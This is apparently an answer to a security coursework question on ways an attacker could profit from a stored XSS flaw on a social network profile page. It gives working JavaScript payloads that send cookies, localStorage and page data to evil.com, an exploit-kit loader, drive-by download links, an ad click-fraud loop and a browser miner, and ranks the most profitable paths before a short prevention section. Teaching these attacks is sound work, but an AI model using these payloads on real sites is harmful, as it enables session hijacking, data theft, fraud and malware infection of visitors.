# Question B: Monetizing the Vulnerability via Stored Cross-Site Scripting (XSS)

## Attack Description

Eve can monetize the stored XSS vulnerability in her profile page through several revenue-generating techniques. Each exploits the fact that arbitrary HTML/JavaScript she embeds in her *about me* section executes in every logged-in visitor's browser, in the context of friendly.com.

---

## Method 1: Affiliate Marketing and CPA Networks

### Mechanism

Eve embeds affiliate links or referral codes within the HTML content of her profile. When a visitor clicks on one of these links, the affiliate/CPA (cost-per-action) network records the click and credits Eve with a commission.

Concrete implementation:

```html
<a href="https://affiliate-program.example.com/ref/eve123?utm_source=friendly.com" target="_blank">
  Check out this amazing deal!
</a>
```

Or more covertly, embedding an invisible iframe that loads an affiliate landing page:

```html
<iframe src="https://affiliate-program.example.com/ref/eve123" width="1" height="1" style="display:none;">
```

### Monetization

- **Pay-per-click**: Eve earns a fixed amount each time a visitor clicks a link.
- **Pay-per-action**: Eve earns a commission when a visitor completes a purchase, signs up for a service, or performs another defined action after following the link.

Since the injected content lives on the profile page (which is trusted content from the same origin), visitors are more likely to click on it than on external malicious links, as it appears embedded within the legitimate social network.

---

## Method 2: Ad Revenue and Click Fraud

### Mechanism

Eve embeds advertisements (or fake advertisements) within her profile page. This can take several forms:

**a) Legitimate ad networks**: Embedding ad code from a network (e.g., Google AdSense) that pays per impression or per click.

```html
<script async src="https://ads.example.com/ads.js"></script>
<ins class="adsbyexample" data-ad-slot="12345"></ins>
```

**b) Click fraud via auto-clicked ads**: Embedding scripts that programmatically generate fake clicks on ads, generating illegitimate ad revenue.

```html
<script>
  // Auto-click on embedded ad elements
  setInterval(function() {
    var adButtons = document.querySelectorAll('.ad-click-button');
    adButtons.forEach(function(btn) {
      btn.click(); // Programmatically trigger a click
    });
  }, 5000);
</script>
```

**c) Ad injection / malvertising**: Loading malicious ad content via iframes that redirect visitors to high-CPM landing pages or generate pop-up ad revenue.

```html
<iframe src="http://malvertising.example.com/pop" width="800" height="600"></iframe>
```

### Monetization

- **Per-impression revenue (CPM)**: Earned each time the ad is displayed.
- **Per-click revenue (CPC)**: Earned when a visitor clicks the ad. Auto-clicking can fraudulently inflate this.

---

## Method 3: Selling Harvested User Data

### Mechanism

As established in Part A, Eve can use her stored XSS to collect personal information about every visitor to her profile. This includes usernames, and potentially more sensitive data if the page exposes it in the DOM (e.g., email addresses, real names, location data, or other profile information). She can also collect session cookies and other authentication tokens.

```html
<script>
  // Harvest sensitive information from the page
  var userInfo = {
    username: document.querySelector('.username').innerText,
    email: document.querySelector('.user-email') ? document.querySelector('.user-email').innerText : '',
    cookie: document.cookie
  };

  // Exfiltrate data to Eve's server
  fetch('https://evil.com/collect', {
    method: 'POST',
    body: JSON.stringify(userInfo)
  });
</script>
```

### Monetization

- **Direct sale of user data**: Sell the harvested data (usernames, email addresses, cookies) to third-party data brokers, spammers, or credential stuffing services.
- **Identity theft and account takeover**: Use stolen session cookies to impersonate victims, then sell their accounts on underground markets.
- **Targeted phishing**: Use harvested usernames and profile details to craft convincing spear-phishing attacks, then sell access to phishing kits.
- **Credential stuffing databases**: Compile cookies and session tokens into databases sold for account takeover attacks.

---

## Method 4: Malware Distribution (Malvertising)

### Mechanism

Eve embeds malicious code in her profile that exploits browser or plugin vulnerabilities when executed by visitors. This typically involves:

**Exploit kits**: Loading a JavaScript-based exploit kit that detects the victim's browser version, installed plugins, and OS, then serves an appropriate exploit payload.

```html
<script src="http://evil.com/exploit-kit.js"></script>
```

**Drive-by downloads**: Triggering automatic downloads of malware (e.g., trojans, ransomware, spyware) under the guise of legitimate software.

```html
<a href="http://evil.com/download/cleaner.exe" onclick="window.open('http://evil.com/download/cleaner.exe'); return false;">
  Download free system cleaner
</a>
```

### Monetization

- **Ransomware**: Infecting victims with ransomware and demanding payment for decryption keys.
- **Spyware**: Installing keyloggers or screen recorders to harvest credentials, which are then sold on underground markets.
- **Botnet recruitment**: Enlisting infected machines into a botnet, which is rented out for DDoS attacks, spam distribution, or further click fraud.

---

## Method 5: Cryptocurrency Mining (Cryptojacking)

### Mechanism

Eve embeds a JavaScript-based cryptocurrency mining script (such as Coinhive-style miners) into her profile. When visitors load her profile page, the mining script runs in their browsers, using their CPU resources to mine cryptocurrency (e.g., Monero) that is sent to Eve's wallet address.

```html
<script src="https://coin-hashing.example.com/miner.js"></script>
<script>
  var miner = new CoinHive.Anonymous('YOUR_PUBLIC_KEY_HERE', { throttle: 0.3 });
  miner.start();
</script>
```

### Monetization

- **Direct cryptocurrency earnings**: Every visitor to Eve's profile contributes computational power to mining blocks that reward Eve's wallet.
- **Passive and scalable revenue**: Since the attack is stored (persists on the server), Eve earns mining rewards passively from every visitor, scaling with traffic.

---

## Method 6: Account Takeover and Fraud

### Mechanism

Combining the data harvesting capability (Part A) with additional exfiltration of sensitive session data:

```html
<script>
  // Steal session cookies, authentication tokens, and any CSRF tokens
  var stolenData = {
    cookies: document.cookie,
    localStorage: JSON.parse(JSON.stringify(localStorage)),
    sessionStorage: JSON.parse(JSON.stringify(sessionStorage)),
    // Attempt to harvest any tokens or secrets from the DOM
    pageContent: document.documentElement.innerHTML
  };

  // Send to Eve's server
  var img = document.createElement('img');
  img.src = 'http://evil.com/steal?' + encodeURIComponent(JSON.stringify(stolenData));
  document.body.appendChild(img);
</script>
```

### Monetization

- **Selling compromised accounts**: Take over harvested accounts and sell them on dark web marketplaces.
- **Fraudulent transactions**: Use compromised accounts to make purchases, transfer funds, or commit identity fraud.
- **Social engineering escalation**: Use trusted account access to phish additional contacts from the victim's network.

---

## Summary Table

| Method | Revenue Model | Requires |
|--------|--------------|----------|
| Affiliate marketing | Pay-per-click / Pay-per-action | Clickable affiliate links in HTML |
| Ad revenue / Click fraud | Per-impression / Per-click | Embedded ad scripts |
| Data selling | Direct sale of personal data | XSS data exfiltration scripts |
| Malware distribution | Ransomware / Botnet / Spyware sales | Exploit kits or drive-by payloads |
| Cryptojacking | Cryptocurrency mining | Embedded mining scripts |
| Account takeover | Account sales / Fraud | Session cookie / token theft |

---

## Most Direct and Effective Monetization Path

The **most direct and scalable monetization path** for Eve is **affiliate marketing combined with ad revenue**:

1. She embeds a large number of clickable affiliate links and ad units in her *about me* section.
2. Because the content appears within the trusted context of a social network profile (friendly.com), visitors are far more likely to interact with it than with clearly malicious content.
3. She earns revenue passively from every visitor, without needing to perform any additional work beyond the initial stored XSS injection.
4. The stored nature of the attack means the revenue accumulates continuously over time as more users visit her profile.

A **higher-value but riskier path** is **data selling and account takeover**, which can generate substantially more per victim but may attract law enforcement attention and depends on the sensitivity of data the victim's profile and session provide.

---

## Prevention

To prevent monetization of this vulnerability, friendly.com should:

1. **Sanitize all user-generated HTML** on input using a strict whitelist-based sanitization library (e.g., DOMPurify), stripping all `<script>` tags, `on*` event handlers, and other JavaScript execution vectors.
2. **Escape HTML entities** on output, ensuring user-supplied content is always rendered as plain text.
3. **Implement a strict Content Security Policy (CSP)** via HTTP headers (`Content-Security-Policy: default-src 'self'; script-src 'self';`) to prevent unauthorized script execution, even if XSS is not fully prevented.
4. **Use HttpOnly and Secure flags** on cookies to prevent JavaScript from reading session tokens, mitigating account takeover.
5. **Rotate session tokens** regularly and implement token binding to limit the value of stolen cookies.
